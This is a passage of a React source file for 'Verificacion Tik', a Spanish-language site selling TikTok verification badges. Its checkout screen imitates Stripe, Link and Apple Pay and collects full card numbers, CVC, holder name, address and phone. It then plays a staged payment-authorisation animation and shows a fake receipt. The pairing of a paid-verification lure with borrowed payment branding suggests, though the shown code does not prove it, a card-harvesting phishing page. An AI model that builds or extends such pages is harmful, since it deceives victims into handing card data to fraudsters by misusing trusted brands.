    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `recibo-${ref}.txt`;
    a.click();
    setTimeout(() => URL.revokeObjectURL(url), 2000);
  };

  const R = 54;
  const CIRC = 2 * Math.PI * R;

  /* ---------- carga ---------- */
  if (phase === "processing") {
    return (
      <div className="fixed inset-0 z-[85] flex justify-center bg-white font-[system-ui,-apple-system,'Segoe_UI',Roboto,Helvetica,Arial,sans-serif]">
        <div className="flex w-full max-w-[430px] flex-col items-center justify-center px-8 pb-16">
          <div className={`flex flex-col items-center transition-opacity duration-500 ${progress > 86 ? "opacity-0" : "opacity-100"}`}>
            <div className="relative h-[136px] w-[136px]">
              <svg viewBox="0 0 136 136" className="h-full w-full -rotate-90" aria-hidden="true">
                <defs>
                  <linearGradient id="pl-grad" x1="0" y1="0" x2="1" y2="1">
                    <stop offset="0" stopColor="#00b45c" />
                    <stop offset="1" stopColor="#14e07a" />
                  </linearGradient>
                </defs>
                <circle cx="68" cy="68" r={R} fill="none" stroke="#eef0f4" strokeWidth="4" />
                <circle
                  cx="68" cy="68" r={R} fill="none"
                  stroke="url(#pl-grad)" strokeWidth="4" strokeLinecap="round"
                  strokeDasharray={CIRC} strokeDashoffset={CIRC * (1 - progress / 100)}
                />
              </svg>
              <div className="absolute inset-0 flex flex-col items-center justify-center">
                <span className="text-[28px] font-semibold leading-none tabular-nums tracking-[-0.04em] text-[#0f1520]">
                  {Math.round(progress)}
                  <span className="ml-[1px] align-super text-[13px] font-medium text-[#a8aeb9]">%</span>
                </span>
                <span className="mt-1.5 text-[8.5px] font-semibold uppercase tracking-[0.2em] text-[#a8aeb9]">Procesando</span>
              </div>
            </div>

            <p className="mt-9 text-[15px] font-medium tracking-[-0.01em] text-[#0f1520]">Autorizando el pago</p>
            <p className="mt-2 flex items-center gap-1.5 text-[12.5px] text-[#8d949f]">
              {picked.brand && <Logo brand={picked.brand} />} •••• {picked.last4} · {price}
            </p>

            <p className="mt-12 text-[11px] text-[#a8aeb9]">No cierres esta pantalla</p>
          </div>
        </div>
      </div>
    );
  }

  /* ---------- compra realizada ---------- */
  if (phase === "done") {
    return (
      <div className="fixed inset-0 z-[85] flex justify-center overflow-y-auto bg-white font-[system-ui,-apple-system,'Segoe_UI',Roboto,Helvetica,Arial,sans-serif]">
        <style>{`
          @keyframes ps-enter { from { opacity: 0; transform: translateY(14px) } to { opacity: 1; transform: translateY(0) } }
        `}</style>

        <div
          className="flex min-h-full w-full max-w-[430px] flex-col"
          style={{ animation: "ps-enter .55s cubic-bezier(.22,.61,.36,1) both" }}
        >
          <div className="flex items-center justify-between border-b border-[#eceef1] px-5 py-3.5">
            <div className="flex items-center gap-2">
              <TikTokGlyph size={22} />
              <span className="text-[13px] font-medium tracking-[-0.01em] text-[#3f4652]">Verificacion Tik</span>
            </div>
            <span className="flex items-center gap-1.5 rounded-full bg-[#edf7f1] px-2.5 py-1 text-[9.5px] font-bold uppercase tracking-[0.12em] text-[#0f7b45]">
              <span className="h-1.5 w-1.5 rounded-full bg-[#0f9d58]" /> Pagado
            </span>
          </div>

          <div className="flex flex-1 flex-col px-6 pb-[max(28px,env(safe-area-inset-bottom))] pt-10">
            <div className="flex h-14 w-14 items-center justify-center rounded-2xl bg-[#edf7f1]">
              <Check className="h-6 w-6 text-[#0f7b45]" strokeWidth={2.6} />
            </div>

            <h1 role="status" className="mt-6 text-[27px] font-semibold leading-[1.12] tracking-[-0.035em] text-[#0f1520]">
              Compra realizada<br />con éxito
            </h1>
            <p className="mt-3 text-[14.5px] leading-[1.6] text-[#69707d]">
              Hemos registrado tu pago del plan {plan.name} para @{username}. Guarda la referencia para cualquier consulta.
            </p>

            <div className="mt-8 overflow-hidden rounded-2xl border border-[#e9ebef]">
              <div className="flex items-baseline justify-between gap-4 bg-[#fafbfc] px-4 py-4">
                <div>
                  <p className="text-[9.5px] font-semibold uppercase tracking-[0.16em] text-[#8b929e]">Total pagado</p>
                  <p className="mt-1.5 text-[23px] font-semibold leading-none tabular-nums tracking-[-0.03em] text-[#0f1520]">{price}</p>
                </div>
                <span className="rounded-full border border-[#e3e6ea] bg-white px-2.5 py-1 text-[10px] font-medium uppercase tracking-[0.08em] text-[#8b929e]">
                  Pago único
                </span>
              </div>

              <dl className="divide-y divide-[#f0f2f5] px-4 text-[13.5px]">
                <div className="flex items-center justify-between gap-4 py-3">
                  <dt className="text-[#69707d]">Concepto</dt>
                  <dd className="text-right font-medium text-[#0f1520]">Verificacion Tik · Plan {plan.name}</dd>
                </div>
                <div className="flex items-center justify-between gap-4 py-3">
                  <dt className="text-[#69707d]">Método</dt>
                  <dd className="flex items-center gap-1.5 font-medium text-[#0f1520]">
                    {picked.brand && <Logo brand={picked.brand} />} •••• {picked.last4}
                  </dd>
                </div>
                <div className="flex items-center justify-between gap-4 py-3">
                  <dt className="text-[#69707d]">Fecha</dt>
                  <dd className="text-right font-medium text-[#0f1520]">
                    {new Date().toLocaleString("es", { dateStyle: "medium", timeStyle: "short" })}
                  </dd>
                </div>
                <div className="flex items-center justify-between gap-4 py-3">
                  <dt className="text-[#69707d]">Referencia</dt>
                  <dd className="font-semibold tabular-nums tracking-[0.04em] text-[#0f1520]">{ref}</dd>
                </div>
              </dl>
            </div>

            <div className="mt-4 flex items-start gap-2.5 rounded-xl bg-[#f4f8f5] px-4 py-3.5">
              <Clock className="mt-[1px] h-4 w-4 shrink-0 text-[#0f7b45]" strokeWidth={1.9} />
              <p className="text-[12.5px] leading-[1.55] text-[#3f5245]">
                Tu solicitud ya está en revisión. Entrega estimada en {plan.delivery}.
              </p>
            </div>

            <p className="mt-3 text-[11.5px] leading-relaxed text-[#8d949f]">
              {sendOk === false
                ? `Sin confirmación del servidor. Escríbenos indicando la referencia ${ref}.`
                : "La verificación final la decide TikTok."}
            </p>

            <div className="mt-auto pt-8">
              <button
                type="button"
                onClick={downloadReceipt}
                className="flex h-[50px] w-full items-center justify-center rounded-full bg-[#0f1520] text-[15px] font-semibold text-white transition-colors hover:bg-[#1b2431] active:scale-[0.99]"
              >
                Descargar comprobante
              </button>
              <button
                type="button"
                onClick={onClose}
                className="mt-2.5 h-[50px] w-full rounded-full border border-[#e3e6ea] bg-white text-[15px] font-medium text-[#3f4652] transition-colors hover:bg-[#f6f7f9]"
              >
                Listo
              </button>
            </div>
          </div>
        </div>
      </div>
    );
  }

  /* ---------- formulario ---------- */
  return (
    <div className="fixed inset-0 z-[80] overflow-y-auto overscroll-contain bg-white" style={{ WebkitOverflowScrolling: "touch" }}>
      <style>{`
        @keyframes ps-shake { 0%,100% { transform: translateX(0) } 25% { transform: translateX(-4px) } 75% { transform: translateX(4px) } }
        @keyframes ps-sheet { from { transform: translateY(100%) } to { transform: translateY(0) } }
        @keyframes ps-veil { from { opacity: 0 } to { opacity: 1 } }
        .ps-sheet { animation: ps-sheet .34s cubic-bezier(.32,.72,0,1) both; }
        .ps-veil { animation: ps-veil .22s ease-out both; }
        .ps-field { width: 100%; height: 44px; background: transparent; padding: 0 13px; font-size: 16px; color: #111; outline: none; }
        .ps-field::placeholder { color: #9b9b9b; }
      `}</style>

      <div className="min-h-full bg-white font-[system-ui,-apple-system,'Segoe_UI',Roboto,Helvetica,Arial,sans-serif]">
        <form onSubmit={startPay} noValidate className="mx-auto w-full max-w-[414px] bg-white pb-10 text-[#1a1a1a] antialiased">
          {/* ---------- cabecera oscura ---------- */}
          <div className="bg-black px-[17px] pb-[26px] pt-[max(10px,env(safe-area-inset-top))] text-center text-white">
            <div className="flex items-center justify-between">
              <div className="flex min-w-0 items-center gap-[10px]">
                <button type="button" onClick={onClose} aria-label="Volver"
                  className="-ml-[8px] flex h-[34px] w-[34px] shrink-0 items-center justify-center rounded-full text-white/70 transition-colors hover:bg-white/10 active:bg-white/15">
                  <ChevronLeft className="h-[24px] w-[24px]" strokeWidth={2} />
                </button>
                <span className="h-[30px] w-[30px] shrink-0 overflow-hidden rounded-full ring-1 ring-white/10">
                  <TikTokGlyph size={30} />
                </span>
                <span className="truncate text-[16px] font-medium leading-none text-white">Verificacion Tik</span>
              </div>
              <button type="button" onClick={() => setLegal("details")}
                className="flex shrink-0 items-center gap-[6px] pl-3 text-[16px] text-white/95 transition-opacity hover:opacity-75">
                <span className="underline decoration-white/70 decoration-dotted decoration-[1.3px] underline-offset-[5px]">Detalles</span>
                <ChevronDown className="h-[18px] w-[18px]" strokeWidth={2.4} />
              </button>
            </div>

            <p className="mt-[26px] text-[16px] leading-snug text-[#a3a3a3]">
              Suscríbete a Verificacion Tik - {plan.name}
            </p>

            <p className="mt-[10px] flex items-baseline justify-center gap-[8px]">
              <span className="text-[32px] font-bold leading-none tracking-[-0.02em] text-white tabular-nums">{price}</span>
              <span className="text-[16px] font-medium text-[#a3a3a3]">pago único</span>
            </p>

            <button type="button" onClick={() => setLegal("details")}
              className="mt-[16px] inline-flex h-[44px] items-center justify-center gap-[8px] rounded-[10px] bg-[#2a2a2a] px-[18px] text-[16px] font-normal text-white transition-colors hover:bg-[#333] active:bg-[#3b3b3b]">
              Ver detalles <ChevronDown className="h-[18px] w-[18px]" strokeWidth={2.2} />
            </button>

            <div className="mt-[18px] grid grid-cols-2 gap-[11px]">
              {currencyOptions.map((cur) => {
                const on = currency === cur;
                return (
                  <button key={cur} type="button" onClick={() => setCurrency(cur)} aria-pressed={on}
                    className={`flex h-[64px] items-center justify-center gap-[10px] rounded-[10px] text-[18px] font-normal text-white transition-all duration-150 ${
                      on ? "border-[1.5px] border-white bg-[#1c1c1c]" : "border-[1.5px] border-transparent bg-[#262626] hover:bg-[#2e2e2e]"
                    }`}>
                    <span className="text-[20px] leading-none">{cur === "USD" ? "🇺🇸" : country.flag}</span>
                    {cur}
                  </button>
                );
              })}
            </div>

            <p className="mx-auto mt-[14px] max-w-[350px] text-[14px] leading-[1.5] text-[#8e8e8e]">
              {country.currency === "USD"
                ? "El cargo se hará en dólares estadounidenses."
                : `1 USD = ${country.rate.toFixed(4)} ${country.currency}. Los cargos variarán según los tipos de cambio.`}
            </p>
          </div>

          {/* ---------- tarjeta blanca ---------- */}
          <div className="mx-[14px] mt-[14px] rounded-[16px] border border-[#e6e6e6] bg-white px-[17px] py-[18px] shadow-[0_1px_2px_rgba(16,24,40,.04)]">
            <div className="flex items-center">
              <LinkGlyph />
            </div>

            <button type="button" onClick={openApple} aria-label="Apple Pay"
              className="mt-[16px] flex h-[56px] w-full items-center justify-center rounded-[8px] bg-black text-white transition-transform active:scale-[0.995]">
              <AppleGlyph size={26} />
              <span className="ml-[2px] mt-[2px] text-[30px] font-medium leading-none tracking-[-0.025em]">Pay</span>
            </button>

            <div className="mt-[22px] flex items-center gap-[14px]">
              <span className="h-px flex-1 bg-[#e4e4e4]" />
              <span className="text-[13px] uppercase tracking-[0.09em] text-[#8a8a8a]">O bien</span>
              <span className="h-px flex-1 bg-[#e4e4e4]" />
            </div>

            <button type="button"
              onClick={() => { setSave((s) => !s); emailRef.current?.focus(); }}
              className="mt-[18px] w-full text-center text-[16px] font-bold text-[#00a94f] transition-opacity active:opacity-70">
              Usa la información que tengo guardada
            </button>

            <div className="mt-[14px] rounded-[8px] bg-[#f5f5f5] px-[13px] py-[11px]">
              <div className="flex items-center gap-3">
                <label htmlFor="ps-email" className="w-[108px] shrink-0 text-[14px] leading-tight text-[#6f6f6f]">
                  Correo electrónico
                </label>
                <input id="ps-email" ref={emailRef} type="email" value={email}
                  onChange={(e) => setEmail(e.target.value)}
                  autoComplete="email" inputMode="email" spellCheck={false}
                  className="h-[22px] min-w-0 flex-1 bg-transparent text-[16px] text-[#111] outline-none placeholder:text-[#9b9b9b]" />
              </div>
            </div>

            <h2 className="mt-[24px] text-[17px] font-semibold tracking-[-0.01em] text-[#111]">Método de pago</h2>

            <div className={`mt-[12px] overflow-hidden rounded-[8px] border ${field === "card" || field === "exp" || field === "cvc" || field === "holder" || field === "address" || field === "zip" ? "border-[#df1b41]" : "border-[#e0e0e0]"}`}>
              <div className="flex items-center gap-[12px] px-[13px] pb-[10px] pt-[14px]">
                <Radio on />
                <CardIcon />
                <span className="text-[16px] text-[#111]">Tarjeta</span>
              </div>

              <div className="px-[13px] pb-[14px]">
                <p className="mb-[8px] text-[15px] text-[#111]">Información de la tarjeta</p>

                <div className="overflow-hidden rounded-[8px] border border-[#e0e0e0] bg-white focus-within:border-[#a8a8a8]">
                  <div className="flex h-[46px] items-center gap-2 pl-[12px] pr-[9px]">
                    <input id="ps-number" type="text" placeholder="1234 1234 1234 1234" value={card}
                      onChange={(e) => setCard(formatCardBranded(e.target.value))}
                      autoComplete="cc-number" inputMode="numeric" autoCapitalize="off" spellCheck={false} maxLength={25}
                      aria-invalid={field === "card"}
                      className="h-full min-w-0 flex-1 bg-transparent text-[16px] tracking-[0.01em] text-[#111] outline-none placeholder:text-[#9b9b9b]" />
                    <div className="flex shrink-0 items-center gap-[4px]">
                      {brand ? <Logo brand={brand} /> : (["visa", "mastercard", "amex", "diners"] as const).map((b) => <Logo key={b} brand={b} />)}
                    </div>
                  </div>

                  <div className="grid grid-cols-2 border-t border-[#e0e0e0]">
                    <div id="ps-exp" className="flex h-[46px] items-center border-r border-[#e0e0e0]">
                      <input id="ps-exp-input" type="text" placeholder="MM/AA" value={expiry}
                        onChange={(e) => setExpiry(formatExpiry(e.target.value))}
                        autoComplete="cc-exp" inputMode="numeric" maxLength={5}
                        aria-invalid={field === "exp"}
                        className="h-full w-full bg-transparent px-[12px] text-[16px] text-[#111] outline-none placeholder:text-[#9b9b9b]" />
                    </div>
                    <div id="ps-cvc" className="flex h-[46px] items-center gap-2 pl-[12px] pr-[9px]">
                      <input id="ps-cvc-input" type="text" placeholder="CVC" value={cvc}
                        onChange={(e) => setCvc(onlyDigits(e.target.value, cvvMax))}
                        autoComplete="cc-csc" inputMode="numeric" maxLength={cvvMax}
                        aria-invalid={field === "cvc"}
                        className="h-full min-w-0 flex-1 bg-transparent text-[16px] text-[#111] outline-none placeholder:text-[#9b9b9b]" />
                      <CvcIcon />
                    </div>
                  </div>
                </div>

                <p className="mb-[8px] mt-[16px] text-[15px] text-[#111]">Nombre del titular de tarjeta</p>
                <div id="ps-holder" className={`overflow-hidden rounded-[8px] border bg-white ${field === "holder" ? "border-[#df1b41]" : "border-[#e0e0e0] focus-within:border-[#a8a8a8]"}`}>
                  <input id="ps-name" type="text" placeholder="Nombre completo" value={holder}
                    onChange={(e) => setHolder(e.target.value.toUpperCase())}
                    autoComplete="cc-name" autoCapitalize="characters" spellCheck={false} maxLength={40}
                    aria-invalid={field === "holder"} className="ps-field uppercase placeholder:normal-case" />
                </div>

                <p className="mb-[8px] mt-[16px] text-[15px] text-[#111]">País o región</p>
                <div className="relative overflow-hidden rounded-[8px] border border-[#e0e0e0] bg-white focus-within:border-[#a8a8a8]">
                  <select id="ps-country" value={country.code}
                    onChange={(e) => {
                      const c = findCountry(e.target.value) ?? FALLBACK_COUNTRY;
                      setCountry(c);
                      setCurrency(c.currency);
                    }}
                    className="h-[46px] w-full cursor-pointer appearance-none bg-white pl-[13px] pr-[42px] text-[16px] text-[#111] outline-none">
                    {COUNTRIES.map((c) => <option key={c.code} value={c.code}>{c.flag} {c.name}</option>)}
                  </select>
                  <ChevronDown className="pointer-events-none absolute right-[12px] top-1/2 h-[20px] w-[20px] -translate-y-1/2 text-[#111]" strokeWidth={2.2} />
                </div>

                <div id="ps-address" className={`mt-[9px] overflow-hidden rounded-[8px] border bg-white ${field === "address" ? "border-[#df1b41]" : "border-[#e0e0e0] focus-within:border-[#a8a8a8]"}`}>
                  <input id="ps-address-input" type="text" placeholder="Dirección" value={address}
                    onChange={(e) => setAddress(e.target.value)}
                    autoComplete="street-address" maxLength={80} aria-invalid={field === "address"}
                    className="ps-field" />
                </div>

                <div className="mt-[9px] flex gap-[9px]">
                  <div className="min-w-0 flex-1 overflow-hidden rounded-[8px] border border-[#e0e0e0] bg-white focus-within:border-[#a8a8a8]">
                    <input id="ps-city" type="text" placeholder="Ciudad" value={city}
                      onChange={(e) => setCity(e.target.value)}
                      autoComplete="address-level2" maxLength={60} className="ps-field" />
                  </div>
                  <div id="ps-zip" className={`w-[104px] shrink-0 overflow-hidden rounded-[8px] border bg-white ${field === "zip" ? "border-[#df1b41]" : "border-[#e0e0e0] focus-within:border-[#a8a8a8]"}`}>
                    <input id="ps-zip-input" type="text" placeholder="C.P." value={zip}
                      onChange={(e) => setZip(e.target.value.toUpperCase())}
                      autoComplete="postal-code" inputMode="numeric" maxLength={10} aria-invalid={field === "zip"}
                      className="ps-field" />
                  </div>
                </div>

                <div className="mt-[9px] overflow-hidden rounded-[8px] border border-[#e0e0e0] bg-white focus-within:border-[#a8a8a8]">
                  <div className="flex h-[46px] items-center gap-[9px] pl-[11px] pr-[9px]">
                    <span className="flex shrink-0 items-center gap-[5px] text-[14px] text-[#111]">
                      <span className="text-[17px] leading-none">{country.flag}</span>
                      <span className="tabular-nums text-[#6b6b6b]">+{country.dial}</span>
                    </span>
                    <input id="ps-phone" type="tel" placeholder={country.placeholder} value={phone}
                      onChange={(e) => setPhone(e.target.value.replace(/[^\d\s-]/g, "").slice(0, 15))}
                      autoComplete="tel" inputMode="tel"
                      className="h-full min-w-0 flex-1 bg-transparent text-[16px] text-[#111] outline-none placeholder:text-[#9b9b9b]" />
                  </div>
                </div>

                <label className="mt-[14px] flex cursor-pointer items-start gap-[10px]">
                  <span className="relative mt-[2px] flex h-[19px] w-[19px] shrink-0 items-center justify-center">
                    <input type="checkbox" checked={save} onChange={(e) => setSave(e.target.checked)}
                      className="peer h-[19px] w-[19px] cursor-pointer appearance-none rounded-[4px] border border-[#c9c9c9] bg-white transition-colors checked:border-[#00d66f] checked:bg-[#00d66f]" />
                    <Check className="pointer-events-none absolute h-3 w-3 text-white opacity-0 peer-checked:opacity-100" strokeWidth={3.4} />
                  </span>
                  <span className="text-[14px] leading-[1.42] text-[#4a4a4a]">
                    Guardar mi información de pago
                  </span>
                </label>
              </div>

              <button type="button" onClick={openApple}
                className="flex w-full items-center gap-[12px] border-t border-[#e0e0e0] px-[13px] py-[14px] text-left">
                <Radio on={false} />
                <ApplePayBadge />
                <span className="text-[16px] text-[#111]">Apple Pay</span>
              </button>
            </div>

            {error && (
              <p role="alert" style={{ animation: "ps-shake .3s ease-in-out" }}
                className="mt-3 flex items-start gap-1.5 text-[13px] leading-snug text-[#df1b41]">
                <AlertCircle className="mt-[1px] h-3.5 w-3.5 shrink-0" /> {error}
              </p>
            )}

            <button type="submit"
              className="mt-[18px] flex h-[54px] w-full items-center justify-center rounded-[10px] bg-[#14e07a] text-[17px] font-semibold text-[#0a2540] transition-all duration-150 hover:bg-[#0fd873] active:scale-[0.995]">
              Suscribirse
            </button>

            <p className="mt-[18px] text-center text-[14px] leading-[1.55] text-[#5c5c5c]">
              Si te suscribes, aceptas las{" "}
              <button type="button" onClick={() => setLegal("terms")} className="underline decoration-[#9b9b9b] underline-offset-[3px]">Condiciones</button> y la{" "}
              <button type="button" onClick={() => setLegal("privacy")} className="underline decoration-[#9b9b9b] underline-offset-[3px]">Política de privacidad</button> de Link.
              Además, autorizas a Link a que te cobre por el pago descrito en {currency} a la tasa de cambio que se muestra o que esté vigente al momento de la facturación.
            </p>

            <p className="mt-[14px] text-center text-[14px] leading-[1.55] text-[#5c5c5c]">
              Verificacion Tik proporciona este servicio conforme a sus{" "}
              <button type="button" onClick={() => setLegal("terms")} className="underline decoration-[#9b9b9b] underline-offset-[3px]">Condiciones</button> y su{" "}
              <button type="button" onClick={() => setLegal("privacy")} className="underline decoration-[#9b9b9b] underline-offset-[3px]">Política de privacidad</button>.
            </p>

            <div className="mt-[18px] flex justify-center">
              <span className="flex items-center gap-[8px] rounded-full border border-[#e0e0e0] bg-white px-[14px] py-[9px] text-[14px] text-[#111]">
                Vendido a través de <LinkGlyph small />
              </span>
            </div>
          </div>

          <p className="mt-[16px] flex items-center justify-center gap-[14px] px-[17px] text-[13px] text-[#7a7a7a]">
            <span className="flex items-center gap-[5px]">
              <Lock className="h-3 w-3" strokeWidth={2} /> Pago cifrado
            </span>
            <span className="h-[14px] w-px bg-[#dcdcdc]" />
            <span className="flex items-center gap-[5px]">
              Powered by <span className="text-[15px] font-bold tracking-[-0.05em] text-[#111]">stripe</span>
            </span>
          </p>
        </form>
      </div>

      {/* ---------- hojas legales ---------- */}
      {legal && (
        <div className="fixed inset-0 z-[90] flex items-end justify-center">
          <div className="ps-veil absolute inset-0 bg-black/55" onClick={() => setLegal(null)} />
          <div className="ps-sheet relative flex max-h-[86dvh] w-full max-w-[430px] flex-col overflow-hidden rounded-t-[18px] bg-white pb-[env(safe-area-inset-bottom)]">
            <div className="flex items-center justify-between border-b border-[#ececec] px-4 py-3">
              <h2 className="text-[17px] font-semibold text-[#1a1a1a]">
                {legal === "details" ? "Detalles" : legal === "terms" ? "Condiciones" : "Privacidad"}
              </h2>
              <button type="button" onClick={() => setLegal(null)} aria-label="Cerrar"
                className="flex h-[30px] w-[30px] items-center justify-center rounded-full bg-[#f2f2f2] text-[#6b6b6b] active:bg-[#e6e6e6]">
                <X className="h-4 w-4" strokeWidth={2.6} />
              </button>
            </div>

            <div className="overflow-y-auto px-4 py-4">
              {legal === "details" && (
                <div className="space-y-4">
                  <div className="rounded-[12px] bg-[#f7f7f7] p-4">
                    <div className="flex items-center justify-between text-[15px] text-[#1a1a1a]">
                      <span>Plan {plan.name}</span>
                      <span className="tabular-nums">{price}</span>
                    </div>
                    <div className="mt-2 flex items-center justify-between text-[13.5px] text-[#6b6b6b]">
                      <span>Pago único</span>
                      <span className="tabular-nums">{plan.delivery}</span>
                    </div>
                  </div>

                  <div>
                    <p className="mb-2 text-[13px] font-medium uppercase tracking-[0.03em] text-[#8a8a8a]">Moneda</p>
                    <div className="grid grid-cols-2 gap-2">
                      {currencyOptions.map((cur) => {
                        const on = currency === cur;
                        return (
                          <button key={cur} type="button" onClick={() => setCurrency(cur)}
                            className={`flex h-[46px] items-center justify-center gap-2 rounded-[10px] text-[16px] ${on ? "border-[1.5px] border-[#00d66f] bg-[#00d66f]/8 text-[#1a1a1a]" : "bg-[#f4f4f4] text-[#1a1a1a]"}`}>
                            <span>{cur === "USD" ? "🇺🇸" : country.flag}</span>{cur}
                          </button>
                        );
                      })}
                    </div>
                  </div>

                  <div className="flex items-center gap-3 rounded-[12px] bg-[#f7f7f7] px-4 py-3">
                    <div className="min-w-0 flex-1">
                      <p className="text-[15px] text-[#1a1a1a]">Incluido en el plan</p>
                      <p className="mt-0.5 text-[13px] text-[#6b6b6b]">{plan.features.length} puntos · entrega en {plan.delivery}</p>
                    </div>
                    <BadgeCheck className={`h-6 w-6 shrink-0 ${plan.badge === "pill-gold" ? "text-[#c9a227]" : "text-[#0570de]"}`} strokeWidth={1.75} />
                  </div>

                  <p className="text-[13.5px] leading-relaxed text-[#6b6b6b]">
                    {country.currency === "USD"
                      ? "El cargo se hará en dólares estadounidenses."
                      : `1 USD ≈ ${country.rate.toLocaleString("es")} ${country.currency}. Los cargos pueden variar según los tipos de cambio del emisor.`}
                  </p>
                  <p className="text-[13.5px] leading-relaxed text-[#6b6b6b]">
                    Se hará un cargo único de {price} al confirmar. No hay renovación automática.
                  </p>
                </div>
              )}

              {(legal === "terms" || legal === "privacy") && (
                <div className="space-y-3.5 text-[14px] leading-[1.55] text-[#3f3f3f]">
                  <p className="text-[#8a8a8a]">Última actualización: {new Date().toLocaleDateString()}</p>
                  {legal === "terms" ? (
                    <>
                      <p>Al agregar una forma de pago autorizas a Verificacion Tik a guardar los datos de la tarjeta para las compras que realices dentro del servicio.</p>
                      <p>El cargo se efectúa únicamente cuando confirmas la compra. El plan se cobra una sola vez y no se renueva automáticamente.</p>
                      <p>La entrega del servicio es digital y comienza dentro del plazo indicado en el plan contratado.</p>
                      <p>Si el cobro falla, se intentará con la siguiente forma de pago disponible en tu cuenta. Puedes actualizar o eliminar la tarjeta en cualquier momento.</p>
                      <p>Los reembolsos se evalúan caso por caso y se procesan al mismo medio de pago utilizado, en un plazo de hasta 10 días hábiles.</p>
                      <p>La verificación final la decide TikTok; el plan contratado cubre la preparación y el envío de la solicitud.</p>
                    </>
                  ) : (
                    <>
                      <p>Recopilamos los datos de la tarjeta y la dirección de facturación para procesar el cobro y validar la operación.</p>
                      <p>La dirección IP se usa para estimar la ubicación y ajustar la configuración regional de tu cuenta.</p>
                      <p>Los datos de la tarjeta se transmiten cifrados mediante TLS y no se almacenan en texto plano.</p>
                      <p>No vendemos tus datos. Solo se comparten con el procesador de pagos y el banco emisor para completar la transacción.</p>
                      <p>Puedes solicitar la eliminación de tus datos escribiendo al soporte.</p>
                    </>
                  )}
                </div>
              )}
            </div>

            <div className="border-t border-[#ececec] px-4 py-3">
              <button type="button" onClick={() => setLegal(null)}
                className="h-[46px] w-full rounded-[12px] bg-[#f2f2f2] text-[16px] font-semibold text-[#00a94f] active:bg-[#e6e6e6]">
                Listo
              </button>
            </div>
          </div>
        </div>
      )}

      {apple && (
        <AppleSheet
          plan={plan}
          price={price}
          username={username}
          delivery={plan.delivery}
          onClose={() => setApple(false)}
          onConfirm={confirmPay}
        />
      )}
    </div>
  );
}

export function PricingPlans({ profile, onPay, onIdentify }: { profile: TikTokProfile | null; onPay?: (plan: Plan) => void; onIdentify?: () => void }) {
  const [selected, setSelected] = useState<Plan | null>(null);
  const username = profile?.username ?? "";

  return (
    <div>
      <div className="grid items-stretch gap-5 lg:grid-cols-3">
        {plans.map((p, index) => (
          <article key={p.id} className={`group relative overflow-hidden rounded-[28px] border p-5 shadow-[var(--shadow-card)] ${p.popular ? "border-foreground/30 bg-secondary/45" : "border-border bg-card"}`}>
            <div aria-hidden="true" className="pointer-events-none absolute inset-x-10 top-0 h-px bg-gradient-to-r from-transparent via-foreground/40 to-transparent" />
            <div aria-hidden="true" className="pointer-events-none absolute -right-20 -top-24 h-48 w-48 rounded-full bg-foreground/[0.035] blur-3xl" />

            <div className="relative flex h-full flex-col">
              <div className="flex h-7 items-center justify-between gap-3">
                <span className="font-mono text-[11px] tracking-[0.18em] text-muted-foreground">0{index + 1} / 03</span>
                {p.popular ? (
                  <span className="inline-flex items-center gap-1.5 rounded-full bg-foreground px-3 py-1 text-[10px] font-semibold uppercase tracking-[0.08em] text-background">
                    <Sparkles className="h-3 w-3" strokeWidth={1.8} /> Más elegido
                  </span>
                ) : (
                  <span className="rounded-full border border-border px-3 py-1 text-[10px] font-medium uppercase tracking-[0.08em] text-muted-foreground">Pago único</span>
                )}
              </div>

              <div className="mt-5 flex items-start justify-between gap-4">
                <div className="min-w-0">
                  <h3 className="text-[27px] font-semibold leading-none tracking-[-0.035em]">{p.name}</h3>
                  <p className="mt-2 max-w-[15rem] text-[13px] leading-relaxed text-muted-foreground">{p.tagline}</p>
                </div>
                <span className="flex h-11 w-11 shrink-0 items-center justify-center rounded-2xl border border-border bg-background/50">
                  <BadgeCheck className={`h-5 w-5 ${p.badge === "pill-gold" ? "text-verified-gold" : "text-verified"}`} strokeWidth={1.5} />
                </span>
              </div>

              <div className="mt-5 flex items-center justify-between gap-4 rounded-2xl border border-border/80 bg-background/45 px-4 py-4">
                <div>
                  <p className="text-[10px] font-medium uppercase tracking-[0.14em] text-muted-foreground">Inversión</p>
                  <p className="mt-1 flex items-baseline gap-1.5">
                    <span className="text-[34px] font-semibold leading-none tracking-[-0.045em]">{p.price}</span>
                    <span className="text-[13px] font-medium text-muted-foreground">USD</span>
                  </p>
                </div>
                <div className="border-l border-border pl-4 text-right">
                  <Clock className="ml-auto h-4 w-4 text-muted-foreground" strokeWidth={1.6} />
                  <p className="mt-1.5 text-[10px] uppercase tracking-[0.1em] text-muted-foreground">Entrega</p>
                  <p className="mt-0.5 text-[12px] font-medium">{p.delivery}</p>
                </div>
              </div>

              {profile && <div className="mt-4"><ProfilePreview profile={profile} badge={p.badge} /></div>}

              <div className="mt-5 flex-1 border-t border-border pt-5">
                <p className="text-[10px] font-medium uppercase tracking-[0.16em] text-muted-foreground">Todo lo que incluye</p>
                <ul className="mt-4 space-y-3.5">
                  {p.features.map((f) => (
                    <li key={f.text} className="flex items-center gap-3 text-[13px] leading-snug">
                      <span className="flex h-7 w-7 shrink-0 items-center justify-center rounded-full border border-border bg-background/45">
                        <f.icon className="h-[13px] w-[13px]" strokeWidth={1.7} />
                      </span>
                      <span>{f.text}</span>
                    </li>
                  ))}
                </ul>
              </div>

              <button
                data-plan={p.id}
                onClick={() => { if (!profile) { onIdentify?.(); return; } onPay?.(p); setSelected(p); }}
                className="mt-6 flex h-[52px] w-full items-center justify-between rounded-full bg-foreground px-5 text-[15px] font-semibold text-background transition active:scale-[0.98]"
              >
                <span>{profile ? `Elegir ${p.name}` : "Vincular cuenta"}</span>
                <span className="flex items-center gap-2 text-[13px] font-medium">{profile ? `Pagar ${p.price} USD` : p.name} <CreditCard className="h-4 w-4" strokeWidth={1.7} /></span>
              </button>
            </div>
          </article>
        ))}
      </div>

      <p className="mt-6 px-2 text-center text-[12px] leading-relaxed text-muted-foreground">
        Al pagar aceptas los <Link to="/terminos" className="text-foreground underline underline-offset-2">Términos y condiciones</Link>. La verificación final la decide TikTok.
      </p>
      <p className="mt-2 flex items-center justify-center gap-1.5 text-[12px] text-muted-foreground">
        <Lock className="h-3 w-3" strokeWidth={2} /> Pago cifrado y seguro
      </p>

      {selected && profile && <PaymentSheet plan={selected} username={username} onClose={() => setSelected(null)} />}
    </div>
  );
}